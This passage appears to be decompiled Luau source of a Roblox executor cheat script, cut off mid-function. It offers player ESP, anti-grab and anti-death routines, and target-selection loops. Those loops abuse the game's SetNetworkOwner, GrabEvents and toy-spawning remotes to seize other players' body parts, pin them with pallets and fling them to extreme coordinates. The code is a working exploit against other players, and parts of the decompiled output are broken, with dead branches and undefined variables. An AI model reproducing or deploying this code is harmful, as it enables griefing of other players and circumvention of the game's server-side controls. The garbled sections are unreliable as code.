	v193.Adornee = p21
	v193.Parent = t2.value38

	local vector35 = Vector3.new(X + 0.15, 0.15, 0.15)
	local vector36 = Vector3.new(0, Y / 2, -Z / 2)
	local v196 = p20[4]

	v196.Size = vector35
	v196.CFrame = CFrame.new(vector36)
	v196.Adornee = p21
	v196.Parent = t2.value38

	local vector37 = Vector3.new(X + 0.15, 0.15, 0.15)
	local vector38 = Vector3.new(0, -Y / 2, -Z / 2)
	local v199 = p20[5]

	v199.Size = vector37
	v199.CFrame = CFrame.new(vector38)
	v199.Adornee = p21
	v199.Parent = t2.value38

	local vector39 = Vector3.new(0.15, Y + 0.15, 0.15)
	local vector310 = Vector3.new(X / 2, 0, Z / 2)
	local v202 = p20[6]

	v202.Size = vector39
	v202.CFrame = CFrame.new(vector310)
	v202.Adornee = p21
	v202.Parent = t2.value38

	local vector311 = Vector3.new(0.15, Y + 0.15, 0.15)
	local vector312 = Vector3.new(-X / 2, 0, Z / 2)
	local v205 = p20[7]

	v205.Size = vector311
	v205.CFrame = CFrame.new(vector312)
	v205.Adornee = p21
	v205.Parent = t2.value38

	local vector313 = Vector3.new(0.15, Y + 0.15, 0.15)
	local vector314 = Vector3.new(X / 2, 0, -Z / 2)
	local v208 = p20[8]

	v208.Size = vector313
	v208.CFrame = CFrame.new(vector314)
	v208.Adornee = p21
	v208.Parent = t2.value38

	local vector315 = Vector3.new(0.15, Y + 0.15, 0.15)
	local vector316 = Vector3.new(-X / 2, 0, -Z / 2)
	local v211 = p20[9]

	v211.Size = vector315
	v211.CFrame = CFrame.new(vector316)
	v211.Adornee = p21
	v211.Parent = t2.value38

	local vector317 = Vector3.new(0.15, 0.15, Z + 0.15)
	local vector318 = Vector3.new(X / 2, Y / 2, 0)
	local v214 = p20[10]

	v214.Size = vector317
	v214.CFrame = CFrame.new(vector318)
	v214.Adornee = p21
	v214.Parent = t2.value38

	local vector319 = Vector3.new(0.15, 0.15, Z + 0.15)
	local vector320 = Vector3.new(-X / 2, Y / 2, 0)
	local v217 = p20[11]

	v217.Size = vector319
	v217.CFrame = CFrame.new(vector320)
	v217.Adornee = p21
	v217.Parent = t2.value38

	local vector321 = Vector3.new(0.15, 0.15, Z + 0.15)
	local vector322 = Vector3.new(X / 2, -Y / 2, 0)
	local v220 = p20[12]

	v220.Size = vector321
	v220.CFrame = CFrame.new(vector322)
	v220.Adornee = p21
	v220.Parent = t2.value38

	local vector323 = Vector3.new(0.15, 0.15, Z + 0.15)
	local vector324 = Vector3.new(-X / 2, -Y / 2, 0)
	local v223 = p20[13]

	v223.Size = vector323
	v223.CFrame = CFrame.new(vector324)
	v223.Adornee = p21
	v223.Parent = t2.value38
end

local function v224(p22)
	if not t2.value39.Enabled then
		return
	end

	local isBasePart

	if p22.Name == "PlayerCharacterLocationDetector" then
		isBasePart = p22:IsA("BasePart")
	else
		isBasePart = false
	end

	if not (isBasePart and not t2.value39.ActiveBoxes[p22]) then
		return
	end

	local v226 = t2.value41()

	t2.value42(v226, p22)
	t2.value39.ActiveBoxes[p22] = v226
end

function t2.value43(p23)
	local v227 = t2.value39.ActiveBoxes[p23]

	if not v227 then
		return
	end

	for _, v in ipairs(v227) do
		v.Parent = nil
		v.Adornee = nil
	end

	local CacheStack = t2.value39.CacheStack

	table.insert(CacheStack, v227)
	t2.value39.ActiveBoxes[p23] = nil
end
function Start_PLCD_ESP()
	if t2.value39.Enabled then
		return
	end

	t2.value39.Enabled = true

	local ipairs_ = ipairs
	local value35 = t2.value35

	for _, child in ipairs_(value35.GetChildren(value35)) do
		v224(child)
	end

	local connection = t2.value35.ChildAdded:Connect(function(child)
		task.defer(function()
			v224(child)
		end)
	end)
	local connection2 = t2.value35.ChildRemoved:Connect(function(child)
		t2.value43(child)
	end)
	local Connections = t2.value39.Connections

	table.insert(Connections, connection)

	local Connections2 = t2.value39.Connections

	table.insert(Connections2, connection2)
end
function Stop_PLCD_ESP()
	t2.value39.Enabled = false

	local v239, v240, v241 = ipairs(t2.value39.Connections)

	while true do
		local v242

		v241, v242 = v239(v240, v241)

		if not v241 then
			break
		end

		v242:Disconnect()
	end

	t2.value39.Connections = {}

	for k, _ in pairs(t2.value39.ActiveBoxes) do
		t2.value43(k)
	end
end

t2.value44 = {
	Connection = nil
}

function t2.value45()
	if t2.value44.Connection then
		t2.value44.Connection:Disconnect()
	end

	t2.value44.Connection = t2.value3.RenderStepped:Connect(function()
		if not t2.value6 then
			return
		end

		t2.value6.CameraMaxZoomDistance = 3000

		if t2.value6.CameraMode ~= Enum.CameraMode.Classic then
			t2.value6.CameraMode = Enum.CameraMode.Classic
		end

		t2.value6.DevCameraOcclusionMode = Enum.DevCameraOcclusionMode.Invisicam
	end)
end

t2.value46 = {
	Connection = nil
}

function t1.value2()
	if t2.value46.Connection then
		t2.value46.Connection:Disconnect()
	end

	local Struggle = t2.value2:WaitForChild("CharacterEvents"):FindFirstChild("Struggle")
	local RagdollRemote = t2.value2:WaitForChild("CharacterEvents"):FindFirstChild("RagdollRemote")

	t2.value46.Connection = t2.value3.Heartbeat:Connect(function()
		if not (t2.value8.AntiGrab and t2.value8.AntiGrab.Value) then
			return
		end

		local Character = t2.value6.Character

		if not Character then
			return
		end

		local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
		local Humanoid = Character:FindFirstChild("Humanoid")
		local IsHeld = t2.value6:FindFirstChild("IsHeld")

		if HumanoidRootPart then
			if Humanoid then
				if IsHeld then
					IsHeld = IsHeld.Value == true
				end
			else
				IsHeld = Humanoid
			end
		else
			IsHeld = HumanoidRootPart
		end

		if not IsHeld then
			return
		end

		local function v251()
			if Struggle then
				Struggle:FireServer()
			end

			if not RagdollRemote then
				Humanoid.Sit = false

				return
			end

			RagdollRemote:FireServer(HumanoidRootPart, 0)
			Humanoid.Sit = false
		end

		pcall(v251)
	end)
end
function t1.value1(p24)
	local Character = t2.value37.Character
	local HumanoidRootPart

	if Character then
		HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
	else
		HumanoidRootPart = Character
	end

	if not (Character and HumanoidRootPart) then
		return
	end

	pcall(function()
		rs.CharacterEvents.RagdollRemote:FireServer(HumanoidRootPart, p24 and 1 or 0)
	end)
end

t2.value47 = t1.value2

function t1.value2()
	if not t2.value46.Connection then
		return
	end

	t2.value46.Connection:Disconnect()
	t2.value46.Connection = nil
end

t2.value48 = t1.value2

function t2.value49(p25)
	local LeftLeg = p25:FindFirstChild("Left Leg")

	if not LeftLeg then
		return not LeftLeg
	end

	LeftLeg = p25:FindFirstChild("Right Leg")

	return not LeftLeg
end

t2.value50 = t1.value1

local function v255()
	local Character = t2.value37.Character

	if not Character then
		return false
	end

	local t16 = {}
	local LeftLeg = Character:FindFirstChild("Left Leg")

	if LeftLeg then
		table.insert(t16, LeftLeg)
	end

	local RightLeg = Character:FindFirstChild("Right Leg")

	if RightLeg then
		table.insert(t16, RightLeg)
	end

	if #t16 == 0 then
		return true
	end

	t2.value50(true)
	task.wait(0.3)

	local v260 = false

	for _, v in ipairs(t16) do
		if v then
			v.CFrame = CFrame.new(0, -99999, 0)
			v260 = true
		end
	end

	task.wait(0.1)

	local Torso = Character:FindFirstChild("Torso") or Character:FindFirstChild("HumanoidRootPart")

	if not Torso then
		return v260
	end

	pcall(function()
		rs.GrabEvents.SetNetworkOwner:FireServer(Torso, Torso.CFrame)
	end)

	return v260
end

local CharacterAdded = t2.value37.CharacterAdded

function t1.value1(p26)
	p26:WaitForChild("Humanoid")
	p26:WaitForChild("HumanoidRootPart")
	task.wait(0.2)

	if not DeleteLocalT then
		return
	end

	task.spawn(v255)
end

CharacterAdded:Connect(t1.value1)

local CharacterAdded2 = t2.value37.CharacterAdded

function t1.value1(p27)
	if not DeleteLocalT then
		return
	end

	p27:WaitForChild("Humanoid")

	if not t2.value49(p27) then
		local _ = not DeleteLocalT
	end

	repeat
		task.wait(0.2)
	until t2.value49(p27) or not DeleteLocalT

	if not DeleteLocalT then
		return
	end

	if Monitoring then
		return
	end

	Monitoring = true
	task.spawn(function()
		while DeleteLocalT do
			local Character = t2.value37.Character
			local Humanoid

			if Character then
				Humanoid = Character:FindFirstChildOfClass("Humanoid")
			else
				Humanoid = Character
			end

			if Character and Humanoid then
				if t2.value49(Character) then
					Humanoid.HipHeight = 2
				else
					if DeleteLocalT then
						t2.value49(t2.value37.Character)
					end

					repeat
						task.wait()
					until not DeleteLocalT or t2.value49(t2.value37.Character)
				end
			end

			task.wait()
		end

		Monitoring = false
	end)
end

CharacterAdded2:Connect(t1.value1)
t2.value51 = nil

function t1.value1()
	local Character = t2.value6.Character

	if Character then
	elseif Character then
		t2.value51.TargetCFrame = t2.value6.Character.HumanoidRootPart.CFrame
		t2.value1:Notify({
			Title = "Anti Loop",
			Description = "Position Locked!",
			Time = 2
		})

		return true
	else
		return false
	end

	Character = t2.value6.Character:FindFirstChild("HumanoidRootPart")

	if Character then
		t2.value51.TargetCFrame = t2.value6.Character.HumanoidRootPart.CFrame
		t2.value1:Notify({
			Title = "Anti Loop",
			Description = "Position Locked!",
			Time = 2
		})

		return true
	else
		return false
	end
end

t2.value51 = {
	TargetCFrame = nil,
	Enabled = false,
	Radius = 8,
	StepCount = 8,
	Speed = 40,
	Connection = nil
}
t2.value52 = t1.value1

function t1.value1()
	if t2.value51.Connection then
		t2.value51.Connection:Disconnect()
		t2.value51.Connection = nil
	end

	local Character = t2.value6.Character

	if Character then
		Character = Character:FindFirstChild("HumanoidRootPart")
	end

	local TargetCFrame

	if Character then
		TargetCFrame = t2.value51.TargetCFrame
	else
		TargetCFrame = Character
	end

	if not TargetCFrame then
		return
	end

	Character.CFrame = t2.value51.TargetCFrame
	Character.Velocity = Vector3.zero
	Character.RotVelocity = Vector3.zero
end
function t2.value53()
	if t2.value51.Connection then
		t2.value51.Connection:Disconnect()
	end

	t2.value51.Connection = t2.value3.Heartbeat:Connect(function()
		if not (t2.value51.Enabled and t2.value51.TargetCFrame) then
			return
		end

		local Character = t2.value6.Character

		if Character then
			Character = Character:FindFirstChild("HumanoidRootPart")
		end

		if not Character then
			return
		end

		local StepCount = t2.value51.StepCount
		local math_ = math
		local v275 = 360 / StepCount
		local v276 = math_.floor(tick() * t2.value51.Speed) % t2.value51.StepCount
		local v277 = math.rad(v276 * v275)
		local vector3 = Vector3.new(math.cos(v277) * t2.value51.Radius, 0, math.sin(v277) * t2.value51.Radius)
		local v279 = nil

		local function v280()
			Character.CFrame = t2.value51.TargetCFrame + v279
			Character.Velocity = Vector3.zero
			Character.RotVelocity = Vector3.zero

			if math.random(1, 2) ~= 1 then
				return
			end

			Character.CFrame = Character.CFrame * CFrame.new(0, 500, 0)
		end

		v279 = vector3
		pcall(v280)
	end)
end

t2.value54 = t1.value1

local function v281(p28)
	t2.value51.Enabled = p28

	if t2.value51.Enabled then
		if not t2.value51.TargetCFrame then
			t2.value1:Notify({
				Title = "Anti Loop",
				Description = "first Press a Lock Position!",
				Time = 2
			})
			t2.value51.Enabled = false

			return false
		end

		t2.value53()
	else
		t2.value54()
	end

	return true
end

t2.value55 = {
	Target = nil,
	TargetName = nil,
	Looping = false,
	AutoRagdoll = false,
	OffsetX = 0,
	OffsetY = 0,
	OffsetZ = 0,
	DetentionDist = 19,
	Mode = "Up",
	Segments = 8,
	ImpactPower = 1,
	HammerSpeed = 300000,
	SpamIntensity = 0,
	CreateLineLength = 0,
	UseMathHuge = false,
	RenderConnection = nil,
	CurrentPallet = nil
}
t1.value1 = {
	AutoRagdoll = false,
	Target = nil
}
t2.value56 = nil
t2.value56 = t1.value1

function t1.value1(p29)
	if p29 == "Spawn" then
		local MenuToys = t2.value2:WaitForChild("MenuToys")

		return MenuToys.WaitForChild(MenuToys, "SpawnToyRemoteFunction")
	elseif p29 == "DestroyToy" then
		local MenuToys = t2.value2:WaitForChild("MenuToys")

		return MenuToys.WaitForChild(MenuToys, "DestroyToy")
	else
		local GrabEvents = t2.value2:FindFirstChild("GrabEvents")

		if GrabEvents then
			if p29 == "SetOwner" then
				return GrabEvents.FindFirstChild(GrabEvents, "SetNetworkOwner")
			else
				return nil
			end
		else
			return nil
		end
	end
end

t2.value57 = t1.value1

function t1.value1()
	task.spawn(function()
		while true do
			local SetOwner, v286, AutoRagdoll, PartOwner, AutoRagdoll2, HumanoidRootPart, Target, Humanoid, v293, Ragdolled, isBoolValue, BodyPosition, BodyPosition2, DestroyToy, Parent

			if true then
				if not t2.value56.AutoRagdoll then
					return
				end

				local Spawn = t2.value57("Spawn")
				local Character = t2.value6.Character

				if Character then
					Character = t2.value6.Character:FindFirstChild("HumanoidRootPart")
				end

				if Spawn and Character then
					local v302 = Character.CFrame.LookVector * -24
					local v303 = Character.CFrame + v302

					task.spawn(function()
						local function v304()
							Spawn:InvokeServer("PalletLightBrown", v303, v303.Position)
						end

						pcall(v304)
					end)
				end

				local v305 = workspace:WaitForChild(t2.value6.Name .. "SpawnedInToys", 5)
				local SoundPart = nil
				local PalletLightBrown

				if v305 then
					PalletLightBrown = v305:WaitForChild("PalletLightBrown", 5)

					if PalletLightBrown then
						SoundPart = PalletLightBrown:WaitForChild("SoundPart", 5)
					end
				else
					PalletLightBrown = nil
				end

				if PalletLightBrown and SoundPart then
					SetOwner = t2.value57("SetOwner")
					v286 = false

					while true do
						AutoRagdoll = t2.value56.AutoRagdoll

						if AutoRagdoll then
							AutoRagdoll = PalletLightBrown.Parent
						end

						if not AutoRagdoll then
							break
						end

						PartOwner = SoundPart:FindFirstChild("PartOwner")

						if PartOwner then
							PartOwner = PartOwner.Value == t2.value6.Name
						end

						if PartOwner then
							v286 = true

							return
						end

						if SetOwner then
							pcall(function()
								SetOwner:FireServer(SoundPart, SoundPart.CFrame)

								if not Character then
									return
								end

								SetOwner:FireServer(SoundPart, Character.CFrame)
							end)
						end

						task.wait()

						continue
					end

					if v286 then
						while true do
							AutoRagdoll2 = t2.value56.AutoRagdoll

							if AutoRagdoll2 then
								AutoRagdoll2 = PalletLightBrown.Parent
							end

							if not AutoRagdoll2 then
								break
							end

							task.wait()
							pcall(function()
								local v308 = PalletLightBrown

								for _, descendant in ipairs(v308.GetDescendants(v308)) do
									if descendant:IsA("BasePart") then
										descendant.CanCollide = false
									end
								end
							end)
							HumanoidRootPart = nil
							Target = t2.value56.Target

							if Target then
								Target = t2.value56.Target.Character
							end

							if Target then
								Humanoid = Target:FindFirstChildOfClass("Humanoid")
								v293 = false

								if Humanoid then
									Ragdolled = Humanoid:FindFirstChild("Ragdolled")
									isBoolValue = Ragdolled and Ragdolled:IsA("BoolValue")

									if isBoolValue then
										isBoolValue = Ragdolled.Value
									end

									v293 = isBoolValue and true or v293
								end

								if not v293 then
									HumanoidRootPart = Target:FindFirstChild("HumanoidRootPart") or HumanoidRootPart
								end
							end

							if HumanoidRootPart then
								SoundPart:BreakJoints()
								SoundPart.CFrame = CFrame.new(0, 9999, 0)
								task.wait(0.01)
								SoundPart.CFrame = HumanoidRootPart.CFrame * CFrame.Angles(-1.5707963267948966, 0, 0)
								BodyPosition = SoundPart:FindFirstChildOfClass("BodyPosition")

								if not BodyPosition then
									BodyPosition = Instance.new("BodyPosition")
									BodyPosition.MaxForce = Vector3.new(999999, 999999, 999999)
									BodyPosition.P = 500000
									BodyPosition.D = 5000
									BodyPosition.Parent = SoundPart
								end

								BodyPosition.Position = HumanoidRootPart.Position
							else
								BodyPosition2 = SoundPart:FindFirstChildOfClass("BodyPosition")

								if BodyPosition2 then
									BodyPosition2:Destroy()
								end

								SoundPart.CFrame = CFrame.new(0, 9999, 0)
							end
						end
					end

					DestroyToy = t2.value57("DestroyToy")
					Parent = DestroyToy and PalletLightBrown

					if Parent then
						Parent = PalletLightBrown.Parent
					end

					if Parent then
						pcall(function()
							DestroyToy:FireServer(PalletLightBrown)
						end)
					end
				end
			else
				SetOwner = t2.value57("SetOwner")
				v286 = false

				while true do
					AutoRagdoll = t2.value56.AutoRagdoll

					if AutoRagdoll then
						AutoRagdoll = v_u_324.Parent
					end

					if not AutoRagdoll then
						break
					end

					PartOwner = v_u_323:FindFirstChild("PartOwner")

					if PartOwner then
						PartOwner = PartOwner.Value == t2.value6.Name
					end

					if PartOwner then
						v286 = true

						return
					end

					if SetOwner then
						pcall(function()
							SetOwner:FireServer(v_u_323, v_u_323.CFrame)

							if not v_u_318 then
								return
							end

							SetOwner:FireServer(v_u_323, v_u_318.CFrame)
						end)
					end

					task.wait()

					continue
				end

				if v286 then
					while true do
						AutoRagdoll2 = t2.value56.AutoRagdoll

						if AutoRagdoll2 then
							AutoRagdoll2 = v_u_324.Parent
						end

						if not AutoRagdoll2 then
							break
						end

						task.wait()
						pcall(function()
							local v_u_324_ = v_u_324

							for _, descendant in ipairs(v_u_324_.GetDescendants(v_u_324_)) do
								if descendant:IsA("BasePart") then
									descendant.CanCollide = false
								end
							end
						end)
						HumanoidRootPart = nil
						Target = t2.value56.Target

						if Target then
							Target = t2.value56.Target.Character
						end

						if Target then
							Humanoid = Target:FindFirstChildOfClass("Humanoid")
							v293 = false

							if Humanoid then
								Ragdolled = Humanoid:FindFirstChild("Ragdolled")
								isBoolValue = Ragdolled and Ragdolled:IsA("BoolValue")

								if isBoolValue then
									isBoolValue = Ragdolled.Value
								end

								v293 = isBoolValue and true or v293
							end

							if not v293 then
								HumanoidRootPart = Target:FindFirstChild("HumanoidRootPart") or HumanoidRootPart
							end
						end

						if HumanoidRootPart then
							v_u_323:BreakJoints()
							v_u_323.CFrame = CFrame.new(0, 9999, 0)
							task.wait(0.01)
							v_u_323.CFrame = HumanoidRootPart.CFrame * CFrame.Angles(-1.5707963267948966, 0, 0)
							BodyPosition = v_u_323:FindFirstChildOfClass("BodyPosition")

							if not BodyPosition then
								BodyPosition = Instance.new("BodyPosition")
								BodyPosition.MaxForce = Vector3.new(999999, 999999, 999999)
								BodyPosition.P = 500000
								BodyPosition.D = 5000
								BodyPosition.Parent = v_u_323
							end

							BodyPosition.Position = HumanoidRootPart.Position
						else
							BodyPosition2 = v_u_323:FindFirstChildOfClass("BodyPosition")

							if BodyPosition2 then
								BodyPosition2:Destroy()
							end

							v_u_323.CFrame = CFrame.new(0, 9999, 0)
						end
					end
				end

				DestroyToy = t2.value57("DestroyToy")
				Parent = DestroyToy and v_u_324

				if Parent then
					Parent = v_u_324.Parent
				end

				if Parent then
					pcall(function()
						DestroyToy:FireServer(v_u_324)
					end)
				end
			end

			if t2.value56.AutoRagdoll then
				task.wait(0.5)
			end

			continue
		end
	end)
end

t2.value58 = t1.value1

function t1.value1()
	if t2.value56.AutoRagdoll then
		return false
	elseif t2.value55.Target then
		t2.value56.Target = t2.value55.Target
		t2.value56.AutoRagdoll = true
		t2.value58()

		return true
	else
		t2.value1:Notify({
			Title = "Spam SetOwner",
			Description = "first Select Target!",
			Time = 2
		})

		return false
	end
end

t2.value59 = t1.value1

function t2.value60()
	t2.value56.AutoRagdoll = false
end

t2.value61 = {
	Enabled = false,
	Running = false
}

local function v314()
	local PlotItems = t2.value35:WaitForChild("PlotItems", 5)

	if PlotItems then
		PlotItems = PlotItems:WaitForChild("PlayersInPlots", 5)
	end

	while t2.value61.Enabled do
		local v316 = t2.value35:FindFirstChild(t2.value6.Name .. "SpawnedInToys")

		if v316 and PlotItems then
			local pairs_ = pairs
			local value36 = t2.value36

			for _, player in pairs_(value36.GetPlayers(value36)) do
				local Character = player.Character
				local Parent

				if Character then
					Parent = Character.Parent
				else
					Parent = Character
				end

				if Parent and (PlotItems:FindFirstChild(player.Name) and Character.Parent ~= v316) then
					pcall(function()
						Character.Parent = v316
					end)
				end
			end
		end

		task.wait(0.2)
	end

	t2.value61.Running = false
end

getgenv().AntiDeathT = false

function AntiDeathF()
	local LocalPlayer2 = game:GetService("Players").LocalPlayer
	local v324 = workspace:WaitForChild(LocalPlayer2.Name .. "SpawnedInToys")
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local RunService = game:GetService("RunService")
	local connection = nil

	connection = RunService.Heartbeat:Connect(function()
		if not AntiDeathT then
			connection:Disconnect()

			return
		end

		local Character = LocalPlayer2.Character

		if not Character then
			return
		end

		local InstrumentVoiceMicrophone = v324:FindFirstChild("InstrumentVoiceMicrophone")

		if not InstrumentVoiceMicrophone then
			pcall(function()
				ReplicatedStorage.MenuToys.SpawnToyRemoteFunction:InvokeServer("InstrumentVoiceMicrophone", CFrame.new(0, 0, 0), Vector3.new(0, 0, 0))
			end)

			return
		end

		if not InstrumentVoiceMicrophone:FindFirstChild("HoldPart") then
			return
		end

		local HoldItemRemoteFunction = InstrumentVoiceMicrophone.HoldPart:FindFirstChild("HoldItemRemoteFunction")
		local DropItemRemoteFunction = InstrumentVoiceMicrophone.HoldPart:FindFirstChild("DropItemRemoteFunction")

		if not (HoldItemRemoteFunction and DropItemRemoteFunction) then
			return
		end

		HoldItemRemoteFunction:InvokeServer(InstrumentVoiceMicrophone, Character)
		DropItemRemoteFunction:InvokeServer(InstrumentVoiceMicrophone, CFrame.new(99999, 99999, 99999), Vector3.new(99999, 99999, 99999))
	end)
end

t2.value62 = false
t2.value63 = game.Players.LocalPlayer
t2.value64 = game:GetService("ReplicatedStorage")
t2.value65 = nil
task.spawn(function()
	t2.value65 = workspace:WaitForChild(t2.value63.Name .. "SpawnedInToys")
end)

local ok, result = pcall(function()
	return workspace:WaitForChild("PlotItems"):WaitForChild("PlayersInPlots")
end)

t1.value1 = ok
t1.value1 = t1.value1 and result

local value1 = t1.value1 or Instance.new("Folder")

function t1.value3(p30)
	local Character = t2.value63.Character

	if Character then
		Character = t2.value63.Character:FindFirstChild("HumanoidRootPart")
	end

	if not Character then
		return
	end

	t2.value63.Character.HumanoidRootPart.CFrame = p30
end

t2.value66 = value1
t2.value67 = {}

function t1.value1()
	char = t2.value63.Character

	local char_ = char
	local pairs_, workspace_2

	if not char_ then
		hrp = char_

		if hrp then
			pairs_ = pairs
			workspace_2 = workspace

			for _, descendant in pairs_(workspace_2.GetDescendants(workspace_2)) do
				if descendant.Name == "CreatureBlobman" then
					seat = descendant:FindFirstChild("VehicleSeat")

					if seat then
						weld = seat:FindFirstChild("SeatWeld")

						if weld and weld.Part1 == hrp then
							currentBlobS = descendant
						end
					end
				end
			end
		end

		return
	end

	char_ = char:FindFirstChild("HumanoidRootPart")
	hrp = char_

	if hrp then
		pairs_ = pairs
		workspace_2 = workspace

		for _, descendant in pairs_(workspace_2.GetDescendants(workspace_2)) do
			if descendant.Name == "CreatureBlobman" then
				seat = descendant:FindFirstChild("VehicleSeat")

				if seat then
					weld = seat:FindFirstChild("SeatWeld")

					if weld and weld.Part1 == hrp then
						currentBlobS = descendant
					end
				end
			end
		end
	end
end

t2.value68 = {}

function t1.value2(p31)
	local Character = p31.Character
	local Torso = Character:FindFirstChild("Torso")
	local Character2 = t2.value63.Character

	if Character2 then
		Character2 = Character2:FindFirstChild("HumanoidRootPart")
	end

	local networkPing, v347

	if Character then
	elseif Character then
		networkPing = game:GetService("Players").LocalPlayer:GetNetworkPing()
		v347 = Torso.Position + Torso.Velocity * (networkPing + 0.15)
		Character2.CFrame = CFrame.new(v347) * Torso.CFrame.Rotation

		return true
	else
		return false
	end

	Character = Torso and Character2

	if Character then
		networkPing = game:GetService("Players").LocalPlayer:GetNetworkPing()
		v347 = Torso.Position + Torso.Velocity * (networkPing + 0.15)
		Character2.CFrame = CFrame.new(v347) * Torso.CFrame.Rotation

		return true
	else
		return false
	end
end

t2.value69 = {}
t2.value70 = false
t2.value71 = false
t2.value72 = t1.value1
t2.value73 = t1.value2
t2.value74 = t1.value3

function t2.value75(p32)
	if p32 then
		local Character = p32.Character

		if Character then
			return Character, Character:FindFirstChild("HumanoidRootPart"), Character:FindFirstChild("Head")
		else
			return nil
		end
	else
		return nil
	end
end
function t1.value1()
	t2.value72()

	local t17 = {}

	local function v350(p33)
		if not p33 then
			return false
		end

		local v351, v352, v353 = t2.value75(p33)

		if not (v352 and v353) then
			return false
		end

		local value63 = t2.value63

		if value63 then
			value63 = t2.value63.Character
		end

		if value63 then
			value63 = value63:FindFirstChild("HumanoidRootPart")
		end

		if not value63 then
			return false
		end

		local CFrame_ = value63.CFrame
		local v356 = true

		task.spawn(function()
			while v356 do
				local v357, v358 = t2.value73(p33)

				if v357 and v358 then
					CF = v358
				end

				task.wait()
			end
		end)

		while t2.value71 do
			t2.value64.GrabEvents.SetNetworkOwner:FireServer(v353, v353.CFrame)

			local PartOwner = v353:FindFirstChild("PartOwner")
			local isStringValue = PartOwner and PartOwner:IsA("StringValue")

			if isStringValue then
				isStringValue = PartOwner.Value == t2.value63.Name
			end

			if isStringValue then
				break
			end

			task.wait()
		end

		v356 = false

		local t18 = {
			"NinjaKunai",
			"NinjaShuriken",
			"NinjaKatana",
			"ToolCleaver",
			"ToolDiggingForkRusty",
			"ToolPencil",
			"ToolPickaxe"
		}

		for _, child in ipairs(workspace:GetChildren()) do
			local isFolder = child:IsA("Folder")

			if isFolder then
				isFolder = child.Name:match("SpawnedInToys$")
			end

			if isFolder then
				local GetChildren = child.GetChildren

				for _, v in ipairs(GetChildren(child)) do
					local StickyPart = table.find(t18, v.Name)

					if StickyPart then
						StickyPart = v:FindFirstChild("StickyPart")
					end

					if StickyPart then
						local StickyPart2 = v.StickyPart
						local StickyWeld = StickyPart2:FindFirstChild("StickyWeld")
						local isWeldConstraint = StickyWeld and StickyWeld:IsA("WeldConstraint")

						if isWeldConstraint then
							isWeldConstraint = StickyWeld.Part1
						end

						if isWeldConstraint then
							local t19 = {
								v351:FindFirstChild("Head"),
								v351:FindFirstChild("Torso"),
								v351:FindFirstChild("Left Arm"),
								v351:FindFirstChild("Left Leg"),
								v351:FindFirstChild("Right Arm"),
								v351:FindFirstChild("Right Leg"),
								v352:FindFirstChild("RagdollTouchedHitbox"),
								v352.FindFirstChild(v352, "FirePlayerPart")
							}

							for _, v2 in ipairs(t19) do
								if v2 then
									local v375 = StickyWeld.Part1 == v2
								end

								if v2 then
									local PrimaryPart = v.PrimaryPart or StickyPart2

									if PrimaryPart then
										PrimaryPart = (PrimaryPart.Position - v352.Position).Magnitude <= 10
									end

									if PrimaryPart then
										t2.value64.GrabEvents.SetNetworkOwner:FireServer(StickyPart2, StickyPart2.CFrame)
									end
								end
							end
						end
					end
				end
			end
		end

		t2.value64.GrabEvents.DestroyGrabLine:FireServer(v353, v353.CFrame)
		v352.CFrame = CFrame.new(99999999, 99999999, 99999999)
		task.spawn(function()
			while true do
				if not t2.value71 then
					return
				end

				local Parent = v352 and v352.Parent

				if Parent then
					Parent = v352.Position.Y < 99999
				end

				if Parent then
					local v378 = true

					task.spawn(function()
						while v378 do
							local v379, v380 = t2.value73(p33)

							if v379 and v380 then
								CF = v380
							end

							task.wait()
						end
					end)

					while t2.value71 do
						t2.value64.GrabEvents.SetNetworkOwner:FireServer(v353, v353.CFrame)

						local PartOwner = v353:FindFirstChild("PartOwner")
						local isStringValue = PartOwner and PartOwner:IsA("StringValue")

						if isStringValue then
							isStringValue = PartOwner.Value == t2.value63.Name
						end

						if isStringValue then
							break
						end

						task.wait()
					end

					v378 = false
					t2.value64.GrabEvents.DestroyGrabLine:FireServer(v353, v353.CFrame)
					v352.CFrame = CFrame.new(99999999, 99999999, 99999999)
				end

				task.wait(0.2)
			end
		end)

		if not CFrame_ then
			return true
		end

		t2.value74(CFrame_)

		return true
	end

	task.spawn(function()
		while t2.value71 do
			for _, v in ipairs(t2.value69) do
				local v385 = game.Players:FindFirstChild(v)
				local v386

				if v385 then
					v386 = not table.find(t2.value67, v385.Name)
				else
					v386 = v385
				end

				if v386 then
					local Character = v385.Character

					if Character then
						Character = Character:FindFirstChildOfClass("Humanoid")
					end

					local value65 = not t2.value66:FindFirstChild(v) and t2.value65

					if value65 then
						value65 = t2.value65:FindFirstChild(v)
					end

					if not value65 then
						local v389

						if Character then
							v389 = Character.Health > 0
						else
							v389 = Character
						end

						if v389 then
							if t17[v385] ~= Character and v350(v385) then
								t17[v385] = Character
							end
						else
							t17[v385] = nil
						end

						task.wait(0.05)
					end
				end
			end

			task.wait(0.05)
		end
	end)
end
function t2.value76()
	t2.value72()

	local t20 = {}

	local function v391(p34)
		if not p34 then
			return false
		end

		local v392, v393, v394 = t2.value75(p34)

		if not (v393 and v394) then
			return false
		end

		local value63 = t2.value63

		if value63 then
			value63 = t2.value63.Character
		end

		if value63 then
			value63 = value63:FindFirstChild("HumanoidRootPart")
		end

		if not value63 then
			return false
		end

		local CFrame_ = value63.CFrame
		local v397 = true

		task.spawn(function()
			while v397 do
				local v398, v399 = t2.value73(p34)

				if v398 and v399 then
					CF = v399
				end

				task.wait()
			end
		end)

		while t2.value70 and (p34 and (p34.Character and p34.Character:FindFirstChild("Head"))) do
			t2.value64.GrabEvents.SetNetworkOwner:FireServer(v394, v394.CFrame)

			local PartOwner = v394:FindFirstChild("PartOwner")
			local isStringValue = PartOwner and PartOwner:IsA("StringValue")

			if isStringValue then
				isStringValue = PartOwner.Value == t2.value63.Name
			end

			if isStringValue then
				break
			end

			task.wait()
		end

		v397 = false

		local Humanoid

		if v392 then
			Humanoid = v392:FindFirstChildOfClass("Humanoid")
		else
			Humanoid = v392
		end

		if Humanoid then
			t2.value64.GrabEvents.SetNetworkOwner:FireServer(v394, v394.CFrame)
			t2.value64.GrabEvents.SetNetworkOwner:FireServer(v394, v394.CFrame)
			t2.value64.GrabEvents.SetNetworkOwner:FireServer(v394, v394.CFrame)

			local v403

			if Humanoid.RigType == Enum.HumanoidRigType.R15 then
				v403 = false
			else
				v403 = Humanoid.SeatPart == nil
			end

			if v403 then
				Humanoid.RigType = Enum.HumanoidRigType.R15
			end

			local v404

			if Humanoid.BreakJointsOnDeath == true then
				v404 = Humanoid.SeatPart == nil
			else
				v404 = false
			end

